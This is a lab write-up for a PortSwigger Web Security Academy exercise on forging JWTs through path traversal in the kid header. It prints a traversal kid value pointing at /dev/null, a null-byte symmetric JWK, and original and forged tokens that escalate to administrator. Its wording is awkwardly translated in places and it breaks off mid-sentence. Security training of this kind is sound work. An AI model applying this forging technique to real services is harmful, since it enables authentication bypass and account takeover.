---
title: "JWT Authentication Bypass via kid Path Traversal | PortSwigger"
description: >-
  JWT Authentication Bypass via kid Path Traversal notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: id-card
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# JWT Authentication Bypass via kid Path Traversal

### JWT Authentication Bypass via kid Header Path Traversal

{% embed URL="https://portswigger.net/web-security/JWT/lab-JWT-authentication-bypass-via-kid-header-path-traversal" %}

#### Lab Context

The application uses JWT to manage sessions. To check the signature, the server reads the header of the JWT and recovers the check key from the **file system** based on the value of the `kid` field ( Key ID ). /
Problem: The `kid` value is not properly validated, allowing a **path cross** to point to an arbitrary system file.

Purpose: forge a JWT giving access to `/admin`, then delete user **carlos**.

#### Starting Point

After connecting to `wiener:peter`, you get a valid JWT:

* Header : `alg = HS256`, `kid = <uuid>`
* Payload : `sub = wiener`

```bash
eyJraWQiOiIxZmM4YzUzYS1mMzMwLTRhNGMtODFkOC01ZjNlOGRmMzNkNWMiLCJhbGciOiJIUzI1NiJ9.eyJpc3MiOiJwb3J0c3dpZ2dlciIsImV4cCI6MTc2NzU0OTY1OSwic3ViIjoid2llbmVyIn0.qFrtPadwDKEghfc4hGLNhDQolFAJ6rvPW22120KEGHU
```

<figure><img src="../../.gitbook/assets/image (142).png" alt=""><figcaption></figcaption></figure>

#### Idea of Attack

As `kid` serves as a path to load the key, we can try to get it out of the directory expected with `../` to target a special file: **`/dev/null`**.

* `/dev/null` behaves as a file "empty".
* If the server loads the key from this file, it finds (in this scenario) to check the signature with a key equivalent to **nul / empty**.

<figure><img src="../../.gitbook/assets/image (143).png" alt=""><figcaption></figcaption></figure>

#### Construction of a Symmetrical Key

You generate a zero byte and you encode it in Base64:

* Command:

```bash
echo -ne '/0' | base64

AA==
```

Then you build a symmetrical JWK (`kty: oct`) whose key (`k`) is `AA==`:

```json
{
    "kty": "oct",
    "kid": "9c48f618-fb2c-4bf6-85f6-7cb92c0cfa1c",
    "k": "AA=="
}
```

(The JWK `kid` here serves just tool-side identifier; This is the `k` value.)

<figure><img src="../../.gitbook/assets/image (144).png" alt=""><figcaption></figcaption></figure>

#### Exploitation: `kid` Traversal to `/dev/null`

You then change the header of the JWT to point `kid` to `/dev/null` via cross:

```json
{
    "kid": "../../../../../../../../dev/null",
    "alg": "HS256"
}
```

Then you change the `sub` in the payload to become an admin account (in your case `administrator`) and you sign the JWT in HS256 with the "nulle" key (`AA==`).

<figure><img src="../../.gitbook/assets/image (145).png" alt=""><figcaption></figcaption></figure>

#### Result

Final forged JWT (the one you provide):

* `kid` crosses until `/dev/null`
* `alg` remains `HS256`
* `sub` becomes `administrator`

```bash
eyJraWQiOiIuLi8uLi8uLi8uLi8uLi8uLi8uLi8uLi9kZXYvbnVsbCIsImFsZyI6IkhTMjU2In0.eyJpc3MiOiJwb3J0c3dpZ2dlciIsImV4cCI6MTc2NzU0OTY1OSwic3ViIjoiYWRtaW5pc3RyYXRvciJ9.mSLXreEdgmhgAPOPLS9-j7A1VUiRjK-DA1YvGzqsxOo
```

<figure><img src="../../.gitbook/assets/image (146).png" alt=""><figcaption></figcaption></figure>

The server ** accepts** the token: it confirms that the `kid` resolution is usable and that the signature check is done with a key derived from the target file (here

<figure><img src="../../.gitbook/assets/image (147).png" alt=""><figcaption></figcaption></figure>
